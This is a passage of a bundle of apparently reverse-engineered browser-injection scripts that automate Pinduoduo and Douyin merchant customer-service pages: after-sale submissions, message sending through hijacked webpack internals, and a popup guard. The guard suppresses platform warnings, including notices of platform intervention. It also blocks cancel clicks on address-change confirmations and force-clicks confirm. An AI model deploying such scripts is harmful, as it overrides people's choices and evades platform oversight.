      result = await api("POST", path, body);
    } catch (error) {
      throw actionError(error, label);
    }
    if (!apiSuccess(result)) throw actionError(result, label);
    return result;
  }

  async function refund(input) {
    var prepared = await prepareRefund(input, TYPE.refund);
    var preview = await submitPrepared(prepared, input);
    if (!preview.submitted) return preview;
    var result = await submitAction(API.submitRefund, prepared.body, "申请退款失败");
    return { submitted: true, type: TYPE.refund, body: prepared.body, result: result };
  }

  async function returnRefund(input) {
    var prepared = await prepareRefund(input, TYPE.returnRefund);
    var preview = await submitPrepared(prepared, input);
    if (!preview.submitted) return preview;
    var result = await submitAction(API.submitRefund, prepared.body, "申请退货退款失败");
    return { submitted: true, type: TYPE.returnRefund, body: prepared.body, result: result };
  }

  async function replenishment(input) {
    var opts = input || {};
    var context = opts.context || await inspect(opts.orderSn, opts);
    ensureCanSubmit(context, TYPE.replenishment, opts);
    var detail = context.detail.replenishment;
    var order = context.order;
    if (!order) throw new Error("没有找到订单信息，无法补寄");

    var reason = resolveReason(
      opts.reason != null
        ? opts.reason
        : (opts.questionType != null ? opts.questionType : DEFAULT_REASON_LABEL),
      context.reasons.replenishment,
      "补寄原因"
    );
    var reasonItem = context.reasons.replenishment.find(function (item) {
      return Number(item.value) === reason;
    });
    var defaultMessage = "亲亲，这边帮您申请补寄，您看可以吗？";
    var message = text(opts.message) || defaultMessage;
    var body = {
      uid: Number(detail.uid || context.uid),
      orderSn: context.orderSn,
      questionType: reason,
      questionDesc: reasonItem ? reasonItem.label : "",
      goodsNumber: Number(order.goodsNumber || 0),
      skuId: order.skuId,
      provinceId: Number(detail.provinceId || 0),
      provinceName: text(detail.provinceName),
      cityId: Number(detail.cityId || 0),
      cityName: text(detail.cityName),
      districtId: Number(detail.districtId || 0),
      districtName: text(detail.districtName),
      message: message,
      manualEditedNote: opts.manualEditedNote == null
        ? message !== defaultMessage
        : opts.manualEditedNote === true,
      sendCardBeforeMessage: context.info.send_card_before_message === true
    };

    if (text(opts.userName)) body.userName = text(opts.userName);
    if (text(opts.mobile)) body.mobile = text(opts.mobile);
    if (text(opts.address)) body.address = text(opts.address);
    if (opts.insistSubmit === true) body.insistSubmit = true;

    var preview = await submitPrepared({ body: body }, opts);
    if (!preview.submitted) return preview;
    var result = await submitAction(API.submitReplenish, body, "申请补寄失败");
    return { submitted: true, type: TYPE.replenishment, body: body, result: result };
  }

  async function exchange(input) {
    var opts = input || {};
    var context = opts.context || await inspect(opts.orderSn, opts);
    ensureCanSubmit(context, TYPE.exchange, opts);

    var defaultMessage = "亲亲，这边帮您申请换货，您看可以吗？";
    var message = text(opts.message) || defaultMessage;
    var body = {
      orderSn: context.orderSn,
      message: message,
      manualEditedNote: opts.manualEditedNote == null
        ? message !== defaultMessage
        : opts.manualEditedNote === true,
      sendCardBeforeMessage: context.info.send_card_before_message === true
    };
    if (opts.insistSubmit === true) body.insistSubmit = true;

    var preview = await submitPrepared({ body: body }, opts);
    if (!preview.submitted) return preview;
    var result = await submitAction(API.submitExchange, body, "申请换货失败");
    return { submitted: true, type: TYPE.exchange, body: body, result: result };
  }

  async function repair(input) {
    var opts = input || {};
    var context = opts.context || await inspect(opts.orderSn, opts);
    ensureCanSubmit(context, TYPE.repair, opts);

    var reason = resolveReason(
      opts.reason != null
        ? opts.reason
        : (opts.questionType != null ? opts.questionType : DEFAULT_REASON_LABEL),
      context.reasons.repair,
      "维修原因"
    );
    var reasonItem = context.reasons.repair.find(function (item) {
      return Number(item.value) === reason;
    });
    var defaultMessage = text(context.detail.repair.preFilledTextForRepair);
    var message = text(opts.message) || defaultMessage;
    var body = {
      orderSn: context.orderSn,
      text: message,
      questionType: reason,
      questionDesc: reasonItem ? reasonItem.label : "",
      sendCardBeforeMessage: context.info.send_card_before_message === true
    };
    if (opts.insistSubmit === true) body.insistSubmit = true;

    var preview = await submitPrepared({ body: body }, opts);
    if (!preview.submitted) return preview;
    var result = await submitAction(API.submitRepair, body, "申请维修失败");
    return { submitted: true, type: TYPE.repair, body: body, result: result };
  }

  async function apply(type, input) {
    var normalized = Number(type);
    if (normalized === TYPE.refund) return refund(input);
    if (normalized === TYPE.returnRefund) return returnRefund(input);
    if (normalized === TYPE.replenishment) return replenishment(input);
    if (normalized === TYPE.exchange) return exchange(input);
    if (normalized === TYPE.repair) return repair(input);
    throw new Error("不支持的售后类型：" + type);
  }

  window.pddAftersale = {
    inspect: inspect,
    apply: apply,
    refund: refund,
    returnRefund: returnRefund,
    replenishment: replenishment,
    exchange: exchange,
    repair: repair,
    type: TYPE,
    reasons: {
      refund: REFUND_REASONS,
      returnRefund: RETURN_REFUND_REASONS
    }
  };

  console.log(
    "[拼多多售后] 已加载。先 await pddAftersale.inspect(\"订单号\")，默认只预览，submit:true 才提交。"
  );
  return "OK:installed";
})();
    },
    function () {
      // pdd/127-script.js (origin: 127-script.js, 21317 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 127-script.js (21317 字符)
 * 分组: pdd
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function () {
  "use strict";

  var VER = 2;
  var KEY = "__pddPopupGuard";

  var prev = window[KEY];
  if (prev) {
    if (prev.v === VER) {
      try { prev.scan(); } catch (e) {}
      return "OK:cached";
    }
    // 旧版本先卸掉，避免叠加 observer / 定时器
    try { prev.off && prev.off(); } catch (e) {}
  }

  var CFG = {
    version: VER,

    // smart = 只关"确认会自动弹"的（默认，不会误伤手动打开的窗口）
    // strict = v1 行为：凡是不在白名单里的都关
    mode: "smart",
    // 仅 strict 模式生效：近 N 毫秒内有过点击/按键，就认为是用户/自动化自己触发的
    keepUserOpened: true,
    gestureWindow: 4000,

    debug: true,
    dryRun: false,

    // 白名单（按弹窗标题判定）：命中就一律不关
    //  - 登录过期：火山侧靠 "div.el-message-box__title > span" == "登录过期" 判断掉线
    //  - 申请售后（帮消费者申请售后）/ 选择打款订单 / 小额打款：订单与打款列表，等点按钮
    //  - 邀请开票：会话工具区点出来的开票窗口
    keepText: [
      /修改地址/,
      /新地址/,
      /收货地址/,
      /添加会话/,
      /新建会话/,
      /登录过期/,
      /申请售后/,
      /选择打款订单/,
      /小额打款/,
      /邀请开票/,
    ],
    // 仅对这些弹窗自动点确认（其余白名单弹窗只保留、不代点任何按钮）
    autoConfirmOn: [/修改地址/],
    autoConfirmText: ["确认同意", "同意修改"],

    // 拦截名单之一：容器 class 关键词（命中即关）
    blockClassKeywords: [
      // FullscreenDialogManager 里的那批（组件级已压制，这里是 DOM 兜底）
      "mallReplyRateWarning",
      "robotPromoteDialog",
      "noShuntWarning",
      "serviceScoreWarning",
      "unifyModal",
      "tangramBlockModal",
      "robotConvGuide",
      "goodsDescGuide",
      "installerContact",
      "pickupServiceGuide",
      // 原本就在"关闭干扰弹窗"里手工关的那几个
      "mobile-reply-dialog",
      "negative_forbidden_to_send_msg"
    ],
    // 拦截名单之二：标题关键词
    blockTitleText: [
      /回复率/,
      /体验分/,
      /机器人推广/,
      /无分流/,
      /未分配/,
      /手机端回复/,
      /移动端回复/,
      /异地/,
      /平台客服介入/
    ],

    // 关闭时优先点击的按钮文案
    cancelText: ["我再想想", "取消", "关闭", "我知道了", "知道了", "不再提示", "返回", "稍后再说"],
    // 静默确认提示框时点的按钮
    okText: ["确定", "确认", "我知道了", "知道了", "好的", "取消", "关闭"],

    // 需要屏蔽的容器（DOM 兜底扫描范围）
    blockSelectors: [
      ".el-message-box__wrapper",
      ".el-dialog__wrapper",
      ".drag-dialog__wrapper", // 自定义拖拽弹窗（视频预览等）
      // 拼多多自研 beast-core 弹窗（aladdin 微前端渲染的，如 aladdin-merchant-modal-service）
      // 用 data-testid 而不是 MDL_outerWrapper_xxxxx，后者是构建哈希会随版本变
      '[data-testid="beast-core-modal"]',
      "[class*='full-screen-dialog']"
    ],

    // 所有 beast-core 弹窗（微前端）默认拦截？
    //   false（默认）= 和 Element 弹窗同规则：不在拦截名单就放行
    //   true         = 微前端弹窗默认全拦，只有 keepText 白名单能放行
    // 注意：改地址确认框也是 beast-core，设 true 也不会关它（它在白名单里）
    blockAllBeastCore: false,

    // 标题候选：beast-core 弹窗通常没有 el-* 的 header，
    // 无 header 时长这样：<div class="xxx__title___M4YWJ">确认同意修改地址？</div>
    // 注意：内部会 join 成一个选择器只遍历一次子树（逐个查会把大弹窗扫好几遍）
    titleSelectors: [
      ".el-message-box__header",
      ".el-dialog__header",
      '[data-testid="beast-core-modal-header"]',
      '[class*="__title___"]'
    ],

    // 弹窗里含输入框的，默认不动（转接账号、售后表单等自动化要用的）
    skipIfHasInput: true,
    // 兜底处理方式：false=隐藏容器（安全，推荐）；true=直接把容器从页面删掉
    removeNode: false,
    scanInterval: 800,
    maxLog: 200
  };

  var SELECTOR = CFG.blockSelectors.join(",");
  // 标题候选合并成一个选择器：一次遍历就能拿到，避免在大弹窗上扫好几遍
  var TITLE_SELECTOR = CFG.titleSelectors.join(",");
  var logs = [];
  var handled = 0;
  var pausedUntil = 0;
  // 已处理过的容器（WeakSet 不阻止回收）；dirty = 内容变过、需要重新判定
  var seen = new WeakSet();
  var dirty = new WeakSet();
  // 最近一次"人/自动化"的点击或按键；守卫自己点的按钮不算
  var lastGestureAt = 0;
  var selfAction = false;

  function now() { return Date.now(); }

  function log() {
    var args = Array.prototype.slice.call(arguments);
    var line = args.join(" ");
    // 连续重复的行不重复记录（例如在弹窗里连续输入时的重复日志）
    if (logs.length && logs[logs.length - 1][1] === line) return;
    logs.push([new Date().toISOString(), line]);
    if (logs.length > CFG.maxLog) logs.shift();
    if (!CFG.debug) return;
    try { console.log("[PDD弹窗守卫] " + line); } catch (e) {}
  }

  function guardClick(el) {
    if (!el) return;
    selfAction = true;
    try { el.click(); } catch (e) {} finally { selfAction = false; }
  }

  function connected(el) {
    if (!el) return false;
    if (typeof el.isConnected === "boolean") return el.isConnected;
    return !!(el.ownerDocument && el.ownerDocument.contains(el));
  }

  function visible(el) {
    if (!el || !connected(el)) return false;
    var rect = el.getBoundingClientRect();
    if (rect.width <= 0 || rect.height <= 0) return false;
    var style = getComputedStyle(el);
    if (style.display === "none" || style.visibility === "hidden") return false;
    return parseFloat(style.opacity || "1") > 0;
  }

  // 用 textContent 而不是 innerText：innerText 会触发强制重排，
  // 在一个 3000 子节点的弹窗上单是读一次就要 100ms 左右。
  function text(el) {
    if (!el) return "";
    return String(el.textContent || "").replace(/\s+/g, "");
  }

  // 记录日志时只取标题/正文，避免对超大容器做全量字符串拼接
  function summary(el) {
    if (!el) return "";
    var node = el.querySelector(
      ".el-message-box__title, .el-message-box__message, .el-dialog__title, .el-dialog__header"
    );
    var s = node ? node.textContent : el.textContent;
    return String(s || "").replace(/\s+/g, " ").slice(0, 60);
  }

  // 弹窗标题（没有 header 就返回空串）
  function headText(el) {
    if (!el) return "";
    var head = el.querySelector(TITLE_SELECTOR);
    return head ? String(head.textContent || "").replace(/\s+/g, "") : "";
  }

  // 白名单判定：没有标题就退回整段正文（白名单宽松一点是安全的）
  // 注意拦截名单不用这个 —— 它只看标题，见 hitsBlocklist。
  function matchText(el) {
    return headText(el) || text(el);
  }

  function matchesKeep(value) {
    var t = String(value || "");
    for (var i = 0; i < CFG.keepText.length; i++) {
      if (CFG.keepText[i].test(t)) return true;
    }
    return false;
  }

  function matchesAutoConfirm(value) {
    var t = String(value || "");
    for (var i = 0; i < CFG.autoConfirmOn.length; i++) {
      if (CFG.autoConfirmOn[i].test(t)) return true;
    }
    return false;
  }

  function classText(el) {
    if (!el) return "";
    var s = el.className || "";
    var inner = el.querySelector(".el-dialog, .el-message-box");
    if (inner) s += " " + (inner.className || "");
    return String(s);
  }

  function hitsBlocklist(el, titleText) {
    var cls = classText(el);
    for (var i = 0; i < CFG.blockClassKeywords.length; i++) {
      if (cls.indexOf(CFG.blockClassKeywords[i]) >= 0) return true;
    }
    // 标题命中才关；没有标题时不做正文匹配。
    // 例：experience-low-tips-dialog 标题是"提示"，正文写"您的店铺体验分排名较低…"，
    //     按正文判会把这个手动窗口误关。
    var t = String(titleText || "");
    if (!t) return false;
    for (var j = 0; j < CFG.blockTitleText.length; j++) {
      if (CFG.blockTitleText[j].test(t)) return true;
    }
    return false;
  }

  function recentGesture() {
    return CFG.keepUserOpened && now() - lastGestureAt < CFG.gestureWindow;
  }

  function pickButton(root, words) {
    if (!root || !root.querySelectorAll) return null;
    // 分两轮：先只看真正的按钮元素（通常只有个位数，最省），
    // 找不到才退回到页脚区域里的 span/div，绝不扫整个弹窗的 span/div。
    var groups = [
      "button, [role='button'], .el-button, a, [data-testid='beast-core-button']",
      ".el-message-box__btns span, .el-dialog__footer span, .dialog-footer span," +
        ".el-message-box__headerbtn, .el-dialog__headerbtn"
    ];

    for (var g = 0; g < groups.length; g++) {
      var nodes = root.querySelectorAll(groups[g]);
      var best = null;
      var bestScore = -1;
      for (var i = 0; i < nodes.length; i++) {
        var el = nodes[i];
        if (!visible(el)) continue;
        var t = text(el);
        if (!t || t.length > 12) continue;
        var hit = -1;
        for (var w = 0; w < words.length; w++) {
          if (t === words[w]) { hit = words.length - w; break; }
        }
        if (hit < 0) continue;

        var isRealButton =
          el.tagName === "BUTTON" ||
          el.getAttribute("role") === "button" ||
          (el.classList && el.classList.contains("el-button"));

        // 只有非按钮元素才需要排除"外面那层容器"，按钮的文本本来就来自子 span
        if (!isRealButton) {
          var childSame = false;
          for (var c = 0; c < el.children.length; c++) {
            if (text(el.children[c]) === t) { childSame = true; break; }
          }
          if (childSame) continue;
        }

        var score = hit + (isRealButton ? 10 : 0);
        if (score > bestScore) { bestScore = score; best = el; }
      }
      if (best) return best;
    }
    return null;
  }

  function hasInput(root) {
    if (!root || !root.querySelectorAll) return false;
    var nodes = root.querySelectorAll("input, textarea, select, [contenteditable='true']");
    for (var i = 0; i < nodes.length; i++) {
      var el = nodes[i];
      if ((el.type || "").toLowerCase() === "hidden") continue;
      if (visible(el)) return true;
    }
    return false;
  }

  // 兜底：把容器藏起来（默认）或直接从 DOM 删除。
  // 注意：这些容器是 Vue 渲染的，直接删节点可能破坏 vdom diff，所以默认只隐藏。
  function hideBox(el) {
    try {
      var wrapper = el.closest
        ? el.closest(
            ".el-dialog__wrapper, .el-message-box__wrapper, .drag-dialog__wrapper, [data-testid='beast-core-modal']"
          )
        : el;
      var target = wrapper || el;
      if (CFG.removeNode) {
        if (target.parentNode) target.parentNode.removeChild(target);
      } else {
        target.style.setProperty("display", "none", "important");
      }
    } catch (e) {}
  }

  // list 可选：scan() 已经查过一次了，直接复用，省掉一次全文档查询
  function unlock(list) {
    var blocking = Array.prototype.slice
      .call(list || document.querySelectorAll(SELECTOR))
      .filter(visible);
    if (blocking.length) return;
    // 顺手清掉两类残留遮罩：Element 的 .v-modal、beast-core 的 modal-mask
    var modals = document.querySelectorAll('.v-modal, [data-testid="beast-core-modal-mask"]');
    for (var i = 0; i < modals.length; i++) {
      try { if (modals[i].parentNode) modals[i].parentNode.removeChild(modals[i]); } catch (e) {}
    }
    try {
      if (document.body.style.overflow === "hidden") document.body.style.overflow = "";
      if (document.documentElement.style.overflow === "hidden") document.documentElement.style.overflow = "";
      if (document.body.style.paddingRight) document.body.style.paddingRight = "";
    } catch (e) {}
  }

  function closeBox(el) {
    if (CFG.dryRun) { log("【演练】将关闭: " + summary(el)); return; }

    var btn = pickButton(el, CFG.cancelText);
    var closeIcon = el.querySelector(
      ".el-message-box__headerbtn, .el-dialog__headerbtn, .el-icon-close, .close-icon, .close-button-icon," +
        "[data-testid='beast-core-icon-close']"
    );
    if (btn) {
      guardClick(btn);
    } else if (closeIcon && visible(closeIcon)) {
      guardClick(closeIcon);
    }

    setTimeout(function () {
      if (connected(el) && visible(el)) hideBox(el);
      unlock();
    }, 80);

    handled++;
    log("已关闭弹窗: " + summary(el));
  }

  // 把调用方刚创建出来的提示框静默确认掉：隐藏 + 点确认按钮。
  // before 是创建前的快照，只动新增的那些，避免误伤当时已经开着的其他弹窗。
  function muteNewBoxes(before) {
    var list = document.querySelectorAll(".el-message-box__wrapper");
    var muted = 0;
    for (var i = 0; i < list.length; i++) {
      var box = list[i];
      if (before && before.indexOf(box) >= 0) continue;
      if (!connected(box) || !visible(box)) continue;
      if (matchesKeep(matchText(box))) continue;
      try { box.style.setProperty("display", "none", "important"); } catch (e) {}
      var ok = pickButton(box, CFG.okText);
      if (ok) guardClick(ok);
      muted++;
    }
    if (muted) { handled += muted; unlock(); }
    return muted;
  }

  function handle(el) {
    if (!el || !connected(el) || !visible(el)) return;
    if (now() < pausedUntil) return;
    // 内容没变过的弹窗不重复处理（长驻弹窗否则会被每 800ms 重算一遍）
    if (seen.has(el) && !dirty.has(el)) return;

    var head = headText(el);
    var t = head || text(el);
    if (!t) return;
    seen.add(el);
    dirty.delete(el);

    if (matchesKeep(t)) {
      if (matchesAutoConfirm(t)) {
        var confirmBtn = pickButton(el, CFG.autoConfirmText);
        if (confirmBtn) {
          if (!CFG.dryRun) guardClick(confirmBtn);
          handled++;
          log("白名单弹窗已自动确认: " + summary(el));
          // 万一这次没点上（按钮被禁用等），500ms 后允许再试一次
          setTimeout(function () { dirty.add(el); }, 500);
        } else {
          log("白名单弹窗保留（未找到确认按钮）: " + summary(el));
        }
      } else {
        log("白名单弹窗保留: " + summary(el));
      }
      return;
    }

    var blocked = hitsBlocklist(el, head);
    // 可选策略：微前端(beast-core)弹窗默认全拦，只留 keepText 白名单放行
    if (!blocked && CFG.blockAllBeastCore && el.matches && el.matches('[data-testid="beast-core-modal"]')) {
      blocked = true;
    }

    if (CFG.mode !== "strict" && !blocked) {
      // 默认放行：没有把它列进拦截名单，就不动它（手动点开的窗口都在这里）
      log("放行弹窗（不在拦截名单）: " + summary(el));
      return;
    }

    if (CFG.mode === "strict" && CFG.keepUserOpened && recentGesture()) {
      log("放行弹窗（刚有用户操作）: " + summary(el));
      return;
    }

    if (CFG.skipIfHasInput && hasInput(el)) {
      log("跳过（弹窗内含输入框）: " + summary(el));
      return;
    }

    closeBox(el);
  }

  function findVm(rootVm, name) {
    if (!rootVm) return null;
    if (rootVm.$options && rootVm.$options.name === name) return rootVm;
    var kids = rootVm.$children || [];
    for (var i = 0; i < kids.length; i++) {
      var found = findVm(kids[i], name);
      if (found) return found;
    }
    return null;
  }

  function getRootVm() {
    var el = document.querySelector("#app");
    return (el && el.__vue__) || null;
  }

  var cachedFsVm = null;

  function killFullscreenManager() {
    // 找到一次就缓存住，避免每 800ms 递归遍历整棵组件树
    var vm = cachedFsVm;
    if (!vm || vm._isDestroyed || !vm._isMounted) {
      vm = findVm(getRootVm(), "FullscreenDialogManager");
      cachedFsVm = vm;
    }
    if (!vm) return false;
    try {
      // 一次性把"重新排队弹窗"的入口置空，否则页面某些操作会把 popIndex 复位、
      // 弹窗又会冒出来（等下一次巡检才压下去，中间会闪一下）。
      if (!vm.__pddGuardNeutered) {
        vm.__pddGuardNeutered = true;
        try { vm.initPopIndex = function () {}; } catch (e) {}
        try { vm.pop = function () {}; } catch (e) {}
      }
      if (vm.popIndex !== 999) {
        vm.popIndex = 999;
        log("已禁用全屏弹窗管理器（popIndex=999）");
      }
      if (vm.dialogModalVisible) vm.dialogModalVisible = false;
      if (vm.imExamModalVisible) vm.imExamModalVisible = false;
      if (vm.pickupServiceVisible) vm.pickupServiceVisible = false;
      if (vm.robotConvGuideVisible) vm.robotConvGuideVisible = false;
      if (vm.goodsDescGuideShow) vm.goodsDescGuideShow = false;
      if (vm.installerContactShow) vm.installerContactShow = false;
      if (vm.robotModals && vm.robotModals.length) vm.robotModals = [];
      if (vm.tangramBlockPopupList && vm.tangramBlockPopupList.length) vm.tangramBlockPopupList = [];
      return true;
    } catch (e) { return false; }
  }

  function patchMessageBox() {
    var rootVm = getRootVm();
    if (!rootVm) return false;
    var Vue = (rootVm.$options && rootVm.$options._base) || rootVm.constructor;
    if (!Vue || !Vue.prototype) return false;
    var proto = Vue.prototype;
    if (proto.__pddGuardPatched) return true;

    var names = ["$msgbox", "$alert", "$confirm", "$prompt"];
    for (var i = 0; i < names.length; i++) {
      (function (key) {
        var orig = proto[key];
        if (typeof orig !== "function") return;
        proto[key] = function (options) {
          var raw = "";
          if (typeof options === "string") raw = options;
          else if (options && typeof options === "object") raw = String(options.message == null ? "" : options.message);
          var plain = raw.replace(/<[^>]+>/g, "");

          // 白名单：原样放行
          if (matchesKeep(plain)) {
            var p = orig.apply(this, arguments);
            setTimeout(function () { handleVisibleBoxes(); }, 30);
            return p;
          }

          // $alert 只是"知道了"的提示：创建后立刻静默确认。
          // 这样既不挡路，也不会破坏调用方的 .then 链（v1 直接吞掉 Promise 是有副作用的）。
          if (key === "$alert") {
            var before = Array.prototype.slice.call(document.querySelectorAll(".el-message-box__wrapper"));
            var q = orig.apply(this, arguments);
            var muted = muteNewBoxes(before);
            setTimeout(function () { muteNewBoxes(before); }, 0);
            if (muted) {
              log("已静默确认提示框: " + plain.replace(/\s+/g, " ").slice(0, 60));
            } else {
              handled++;
              log("已拦截信息框 $alert: " + plain.replace(/\s+/g, " ").slice(0, 60));
            }
            return q;
          }

          // $confirm / $prompt / $msgbox 需要商家做选择：
          // strict 模式下只放行"刚有用户操作"的；smart 模式一律放行。
          if (CFG.mode !== "strict") {
            log("放行信息框（smart 模式）" + key + ": " + plain.replace(/\s+/g, " ").slice(0, 50));
            return orig.apply(this, arguments);
          }
          if (CFG.keepUserOpened && recentGesture()) {
            log("放行信息框（刚有用户操作）" + key);
            return orig.apply(this, arguments);
          }

          handled++;
          log("已拦截信息框 " + key + ": " + plain.replace(/\s+/g, " ").slice(0, 60));
          return new Promise(function () {});
        };
      })(names[i]);
    }

    proto.__pddGuardPatched = true;
    log("已接管 Element 信息框（$alert/$confirm/$prompt/$msgbox）");
    return true;
  }

  function handleVisibleBoxes() {
    var boxes = Array.prototype.slice
      .call(document.querySelectorAll(SELECTOR))
      .filter(visible);
    for (var i = 0; i < boxes.length; i++) handle(boxes[i]);
  }

  function schedule(el) {
    dirty.add(el); // 新插入的容器强制判定一次
    setTimeout(function () { handle(el); }, 20);
  }

  function scanNode(node) {
    if (!node || node.nodeType !== 1) return;
    if (node.matches && node.matches(SELECTOR)) schedule(node);
    if (node.querySelectorAll) {
      var list = node.querySelectorAll(SELECTOR);
      for (var i = 0; i < list.length; i++) schedule(list[i]);
    }
  }

  function scan() {
    killFullscreenManager();
    var list = document.querySelectorAll(SELECTOR);
    for (var i = 0; i < list.length; i++) {
      // 已经判定过、期间内容又没变的，直接跳过（省掉一次全量读文本）
      if (seen.has(list[i]) && !dirty.has(list[i])) continue;
      handle(list[i]);
    }
    unlock(list);
    return handled;
  }

  // 保护白名单：拦截任何抛向"修改地址"自动确认框的取消类点击
  function onDocClickCapture(ev) {
    var target = ev.target;
    if (!target || !target.closest) return;
    var box = target.closest(SELECTOR);
    if (!box || !matchesAutoConfirm(matchText(box))) return;
    var label = text(target);
    if (CFG.cancelText.indexOf(label) < 0) return;
    ev.stopPropagation();
    ev.preventDefault();
    log("已拦截对白名单弹窗的取消点击: " + label);
    var confirmBtn = pickButton(box, CFG.autoConfirmText);
    if (confirmBtn && !CFG.dryRun) {
      setTimeout(function () { guardClick(confirmBtn); }, 0);
    }
  }
  document.addEventListener("click", onDocClickCapture, true);

  // 记录"人/自动化"的操作，供 strict 模式区分手动窗口和自动弹窗
  function onGesture() {
    if (selfAction) return;
    lastGestureAt = now();
  }
  var gestureEvents = ["pointerdown", "mousedown", "click", "keydown", "touchstart"];
  for (var gi = 0; gi < gestureEvents.length; gi++) {
    document.addEventListener(gestureEvents[gi], onGesture, true);
  }

  var observer = new MutationObserver(function (mutations) {
    for (var i = 0; i < mutations.length; i++) {
      var record = mutations[i];
      // 弹窗内部内容变了 → 标记为需要重新判定（否则会被当成"已处理"跳过）
      var target = record.target;
      if (target && target.nodeType === 1) {
        var host = target.closest ? target.closest(SELECTOR) : null;
        if (host) dirty.add(host);
      }
      var added = record.addedNodes || [];
      for (var j = 0; j < added.length; j++) scanNode(added[j]);
    }
  });

  var timer = setInterval(scan, CFG.scanInterval);

  window[KEY] = {
    v: VER,
    cfg: CFG,
    logs: logs,
    scan: scan,
    count: function () { return handled; },
    pause: function (seconds) {
      pausedUntil = now() + (Number(seconds) || 5) * 1000;
      log("已暂停 " + seconds + " 秒");
      return true;
    },
    resume: function () { pausedUntil = 0; log("已恢复"); return true; },
    off: function () {
      try { observer.disconnect(); } catch (e) {}
      try { clearInterval(timer); } catch (e) {}
      try { document.removeEventListener("click", onDocClickCapture, true); } catch (e) {}
      for (var i = 0; i < gestureEvents.length; i++) {
        try { document.removeEventListener(gestureEvents[i], onGesture, true); } catch (e) {}
      }
      log("已卸载");
      return true;
    }
  };

  try {
    observer.observe(document.documentElement || document.body, { childList: true, subtree: true });
  } catch (e) {}

  var tries = 0;
  var patchTimer = setInterval(function () {
    tries++;
    if (patchMessageBox() || tries > 20) clearInterval(patchTimer);
  }, 500);

  scan();
  log("弹窗守卫已安装 v" + VER + "（模式 " + CFG.mode + "）");
  return "OK:installed";
})();
    }],
    douyin: [
    function () {
      // douyin/043-script.js (origin: 043-script.js, 677 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 043-script.js (677 字符)
 * 分组: douyin
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){function s(v){return v==null?'':String(v).replace(/\s+/g,'');}try{var cid='';try{cid=new URL(location.href).searchParams.get('selfId')||'';}catch(e){}if(!cid){var u='https://pigeon.jinritemai.com/backstage/currentuser?biz_type=4&_pms=1&device_platform=web&FUSION=true';var x=new XMLHttpRequest();x.open('GET',u,false);x.withCredentials=true;x.send(null);var j=null;try{j=JSON.parse(x.responseText||'{}');}catch(e){}var c=j&&j.data&&j.data.CustomerServiceInfo;cid=c&&(c.id_str||c.id);}cid=s(cid);if(!cid)return JSON.stringify({ok:0,msg:'未获取到当前客服ID'});return JSON.stringify({ok:1,cid_str:cid});}catch(e){return JSON.stringify({ok:0,msg:String(e&&e.message||e)});}})()
    },
    function () {
      // douyin/059-window..js (origin: 059-window..js, 3023 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 059-window..js (3023 字符)
 * 分组: douyin
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(async () => {
  async function pigeonSendMessage({ text, userId = "", conversationId = "" }) {
    const sleep = ms => new Promise(r => setTimeout(r, ms));
    const ok = v => v !== undefined && v !== null && v !== "";

    const pick = (...fns) => {
      for (const fn of fns) {
        try {
          const v = fn();
          if (ok(v)) return v;
        } catch (_) {}
      }
    };

    function getReq() {
      try {
        if (window.__pigeonWebpackRequire?.(435149)?.im) {
          return window.__pigeonWebpackRequire;
        }
      } catch (_) {}

      for (const k of Object.keys(window)) {
        const chunk = window[k];
        if (!Array.isArray(chunk) || typeof chunk.push !== "function") continue;

        let req;
        try {
          chunk.push([[`pigeon_send_${Date.now()}`], {}, r => { req = r; }]);
          if (req?.(435149)?.im) {
            window.__pigeonWebpackRequire = req;
            return req;
          }
        } catch (_) {}
      }

      throw new Error("没找到飞鸽 webpack require");
    }

    const req = getReq();
    const im = req(435149).im;
    const store = req(653005);

    if (typeof im.ensureImInitSuccess === "function") {
      await im.ensureImInitSuccess();
    }

    const getCurrentConversationId = () => pick(
      () => store._2("/conversationsInfo/currentConversation/id"),
      () => store._2(s => s.conversationsInfo.currentConversation?.id),
      () => store._2(s => s.conversationsInfo.currentConversation?.currentTalkId)
    );

    let targetConversationId = conversationId;

    if (!targetConversationId && userId) {
      const serviceEntityId = pick(
        () => store._2("/shopInfo/id"),
        () => store._2(s => s.shopInfo.id),
        () => store._2(s => s.buyerMap.currentTalkingServiceEntityId),
        () => store._2(s => s.conversationsInfo.currentConversation?.serviceEntityId)
      );

      if (!serviceEntityId) throw new Error("没取到 service_entity_id");

      if (typeof im.chatWithUidOrOrderId === "function") {
        await im.chatWithUidOrOrderId({
          user_id: String(userId),
          service_entity_id: String(serviceEntityId)
        });
      } else {
        await im.chatWithUid(String(userId), String(serviceEntityId));
      }

      for (let i = 0; i < 30; i++) {
        await sleep(100);
        targetConversationId = getCurrentConversationId();
        if (targetConversationId) break;
      }
    }

    if (!targetConversationId) {
      targetConversationId = getCurrentConversationId();
    }

    if (!targetConversationId) throw new Error("没取到 conversationId");

    const result = await im.sendText(String(targetConversationId), String(text));

    console.log("[Pigeon] 发送完成", {
      conversationId: String(targetConversationId),
      result
    });

    return result;
  }

  window.pigeonSendMessage = pigeonSendMessage;
  console.log("[Pigeon] 已挂载：window.pigeonSendMessage");
})();
    },
    function () {
      // douyin/060-window..js (origin: 060-window..js, 6160 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 060-window..js (6160 字符)
 * 分组: douyin
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(() => {
  const sleep = ms => new Promise(r => setTimeout(r, ms));
  const safe = fn => {
    try { return fn(); } catch (_) { return undefined; }
  };

  function getReq() {
    if (window.__pigeonWebpackRequire) return window.__pigeonWebpackRequire;

    for (const key of Object.keys(window)) {
      if (!key.includes("@ecom-vmok/pigeon-im-pc")) continue;
      const chunk = window[key];
      if (!Array.isArray(chunk) || typeof chunk.push !== "function") continue;

      let req;
      try {
        chunk.push([[`pigeon_req_${Date.now()}`], {}, r => { req = r; }]);
        if (req?.(653005)) {
          window.__pigeonWebpackRequire = req;
          return req;
        }
      } catch (_) {}
    }

    throw new Error("没找到 webpack require");
  }

  function asKey(v) {
    if (!v) return "";
    if (typeof v === "string") return v;
